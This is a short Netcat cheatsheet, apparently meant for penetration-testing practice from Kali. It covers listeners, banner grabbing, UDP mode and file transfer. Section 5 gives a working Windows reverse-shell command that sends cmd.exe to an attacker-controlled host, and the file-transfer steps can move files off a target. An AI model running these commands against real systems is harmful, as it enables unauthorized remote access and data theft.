# Netcat (`nc`) — Ultra-Easy Complete Cheatsheet

## Quick Placeholder Guide
* **`<TARGET_IP>`**: The victim machine's IP address.
* **`<KALI_IP>`**: Your Kali VPN IP address (`ip a show tun0`).
* **`<RECEIVER_IP>`**: The IP address of the machine receiving a file.
* **`<PORT>`**: The port number you want to use (e.g., `4444`, `7777`, or `443`).

---

## 1. Catch a Reverse Shell (Listener Mode)
Run this on your **Kali** machine to wait for an incoming reverse shell:
```bash
nc -lvnp <PORT>
```
* **`-l`**: Listen mode (wait for a connection).
* **`-v`**: Verbose (show connection messages on screen).
* **`-n`**: No DNS lookup (connect faster using IP addresses directly).
* **`-p <PORT>`**: Port number to listen on.

### Important Listener Rules:
* **No IP Needed on Listener:** You do **not** need to type an IP address when listening (`nc -lvnp 7777`). It automatically listens on all network interfaces (`0.0.0.0`).
* **Common Ports (`443` / `80`):** Ports below `1024` need `sudo`:
  ```bash
  sudo nc -lvnp 443
  ```
* **Better Listener with `rlwrap` (Recommended):**
  Works just like `nc`, but lets you use **Up/Down arrow keys** and **Backspace** cleanly inside reverse shells:
  ```bash
  rlwrap nc -lvnp <PORT>
  ```

---

## 2. Connect to a Target (Client Mode & Banner Grabbing)
Use this on **Kali** to connect to a Bind Shell or check what service is running on an open port:
```bash
nc -nv <TARGET_IP> <PORT>
```

---

## 3. UDP Mode (`-u` Flag)
By default, Netcat only uses **TCP**. Add `-u` when you need **UDP**:
* **Start a UDP Listener:**
  ```bash
  nc -ulvnp <PORT>
  ```
* **Connect to a UDP Port:**
  ```bash
  nc -unv <TARGET_IP> <PORT>
  ```

---

## 4. Transfer Files Using Netcat (When `wget` or `curl` is Missing)

### Step 1: Run on the Machine Receiving the File
```bash
nc -lvnp <PORT> > output_file.txt
```

### Step 2: Run on the Machine Sending the File
```bash
nc -nv <RECEIVER_IP> <PORT> < input_file.txt
```

---

## 5. Execute a Shell Directly (`-e` Flag — Windows / Traditional Netcat)
* On **Linux**, `-e` is usually disabled for security (so we use `mkfifo` named pipes instead).
* On **Windows** (if you upload `nc.exe`), `-e` works directly:
  ```cmd
  nc.exe -nv <KALI_IP> <PORT> -e cmd.exe
  ```
